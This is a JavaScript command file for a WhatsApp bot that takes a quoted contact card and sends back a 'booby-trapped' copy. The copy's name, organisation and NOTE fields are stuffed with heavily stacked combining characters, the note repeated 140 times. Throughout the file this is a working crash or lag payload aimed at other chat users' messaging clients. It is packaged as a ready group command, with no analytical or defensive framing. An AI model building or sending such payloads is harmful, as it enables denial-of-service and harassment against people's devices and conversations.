/**
 * @file src/commands/talghim.js
 * @description أمر .تلغيم / .لغم / .تلغيم_بطاقة للرد على بطاقة جهة اتصال وإرسال نسخة ملغّمة عالية الكثافة
 */

const CONFIG = Object.freeze({
    BOT_NAME: '❄️ 𝑨𝑳𝑽𝑨𝑹𝑰𝑨 𝑩𝑶𝑻 ❄️',
    NOTE_REPEAT_COUNT: 140,
    ZALGO_UP: ['\u0300', '\u0301', '\u0302', '\u0303', '\u0304', '\u0305', '\u0306', '\u0307', '\u0308', '\u030a', '\u030b', '\u030c', '\u030d', '\u030e', '\u0310', '\u0311'],
    ZALGO_DOWN: ['\u0316', '\u0317', '\u0318', '\u0319', '\u031c', '\u031d', '\u031e', '\u031f', '\u0320', '\u0323', '\u0324', '\u0325', '\u0326', '\u0327', '\u0328', '\u0329'],
    ZALGO_MID: ['\u0334', '\u0335', '\u0336', '\u0337', '\u0338', '\u0339', '\u033a', '\u033b', '\u033c', '\u033d', '\u033e']
});

function infectText(text, intensity = 24) {
    const clean = String(text || 'ALVARIA').replace(/[\r\n]+/g, ' ');
    let out = '';
    for (let i = 0; i < clean.length; i++) {
        const ch = clean[i];
        out += ch;
        if (/\s/.test(ch)) continue;
        for (let u = 0; u < intensity; u++) {
            out += CONFIG.ZALGO_UP[(i * 7 + u * 3) % CONFIG.ZALGO_UP.length];
        }
        for (let m = 0; m < Math.max(4, Math.floor(intensity / 2)); m++) {
            out += CONFIG.ZALGO_MID[(i * 5 + m * 2) % CONFIG.ZALGO_MID.length];
        }
        for (let d = 0; d < intensity; d++) {
            out += CONFIG.ZALGO_DOWN[(i * 11 + d * 3) % CONFIG.ZALGO_DOWN.length];
        }
    }
    return out;
}

function extractQuotedContact(message) {
    const ctxInfo =
        message?.message?.extendedTextMessage?.contextInfo ||
        message?.message?.imageMessage?.contextInfo ||
        message?.message?.videoMessage?.contextInfo ||
        message?.message?.documentMessage?.contextInfo ||
        message?.message?.audioMessage?.contextInfo ||
        message?.message?.stickerMessage?.contextInfo ||
        message?.message?.contactMessage?.contextInfo ||
        message?.message?.contactsArrayMessage?.contextInfo ||
        {};

    const quoted = ctxInfo?.quotedMessage;
    if (!quoted) return null;

    if (quoted.contactMessage) {
        return [{
            displayName: quoted.contactMessage.displayName || CONFIG.BOT_NAME,
            vcard: quoted.contactMessage.vcard || ''
        }];
    }

    if (quoted.contactsArrayMessage?.contacts?.length) {
        return quoted.contactsArrayMessage.contacts.map((c) => ({
            displayName: c.displayName || CONFIG.BOT_NAME,
            vcard: c.vcard || ''
        }));
    }

    return null;
}

function extractPhoneFromVcard(vcard = '') {
    const match = String(vcard).match(/TEL[^:]*:([^\r\n]+)/i);
    return match ? match[1].trim() : '+0000000000';
}

function buildInfectedVcard(displayName, phone) {
    const infectedName = infectText(displayName || CONFIG.BOT_NAME, 24);
    const infectedNote = infectText(`${CONFIG.BOT_NAME} • ${displayName}`, 26).repeat(CONFIG.NOTE_REPEAT_COUNT);
    const infectedOrg = infectText('𝑨𝑳𝑽𝑨𝑹𝑰𝑨 • 𝑪𝑶𝑵𝑻𝑨𝑪𝑻', 22);
    const safePhone = String(phone || '+0000000000').replace(/[^\d+]/g, '') || '+0000000000';

    return [
        'BEGIN:VCARD',
        'VERSION:3.0',
        `N:;${infectedName};;;`,
        `FN:${infectedName}`,
        `ORG:${infectedOrg};`,
        `TEL;type=CELL;type=VOICE;waid=${safePhone.replace(/\D/g, '') || '0'}:${safePhone}`,
        `NOTE:${infectedNote}`,
        'END:VCARD'
    ].join('\r\n');
}

export async function talghimCommand(ctx) {
    const { sock, message, jid, reply } = ctx;
    const chatId = jid || message?.key?.remoteJid;
    if (!chatId || !sock?.sendMessage) return;

    try {
        if (message?.key) {
            await sock.sendMessage(chatId, { react: { text: '💣', key: message.key } }).catch(() => {});
        }

        const contacts = extractQuotedContact(message);
        if (!contacts || !contacts.length) {
            const msg = '⚠️ يرجى الرد على **بطاقة جهة اتصال** ثم كتابة `.تلغيم` لتلغيمها وإرسالها.';
            if (typeof reply === 'function') {
                await reply(msg);
            } else {
                await sock.sendMessage(chatId, { text: msg }, message?.key ? { quoted: message } : {});
            }
            return;
        }

        for (const item of contacts) {
            const phone = extractPhoneFromVcard(item.vcard);
            const infectedName = infectText(item.displayName || CONFIG.BOT_NAME, 22);
            const infectedVcard = buildInfectedVcard(item.displayName, phone);

            await sock.sendMessage(
                chatId,
                {
                    contacts: {
                        displayName: infectedName,
                        contacts: [{
                            displayName: infectedName,
                            vcard: infectedVcard
                        }]
                    }
                },
                message?.key ? { quoted: message } : {}
            );
        }
    } catch (err) {
        console.error('[تلغيم] خطأ:', err);
    }
}

export default {
    name: 'تلغيم',
    command: ['تلغيم', 'لغم', 'تلغيم_بطاقة'],
    category: 'group',
    description: 'الرد على بطاقة جهة اتصال لإرسال نسخة ملغّمة عالية الكثافة',
    handler: talghimCommand
};
